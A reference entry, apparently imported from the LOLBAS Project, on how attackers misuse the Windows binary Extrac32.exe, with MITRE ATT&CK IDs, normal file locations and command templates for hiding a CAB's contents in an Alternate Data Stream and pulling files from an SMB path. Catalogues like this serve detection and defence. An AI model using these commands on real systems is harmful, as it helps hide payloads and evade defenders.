---
title: "Extrac32.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, ads, copy, download]
---
# Extrac32.exe

Extract to ADS, copy or overwrite a file with Extrac32.exe

## How attackers use it
- **ADS** (T1564.004): Extracts the source CAB file into an Alternate Data Stream (ADS) of the target file.
  `extrac32 {PATH_ABSOLUTE:.cab} {PATH_ABSOLUTE}:file.exe`
- **ADS** (T1564.004): Extracts the source CAB file on an unc path into an Alternate Data Stream (ADS) of the target file.
  `extrac32 {PATH_ABSOLUTE:.cab} {PATH_ABSOLUTE}:file.exe`
- **Download** (T1105): Copy the source file to the destination file and overwrite it.
  `extrac32 /Y /C {PATH_SMB} {PATH_ABSOLUTE}`
- **Copy** (T1105): Command for copying file from one folder to another
  `extrac32.exe /C {PATH_ABSOLUTE:.source.exe} {PATH_ABSOLUTE:.dest.exe}`

## Normal locations
- `C:\Windows\System32\extrac32.exe`
- `C:\Windows\SysWOW64\extrac32.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
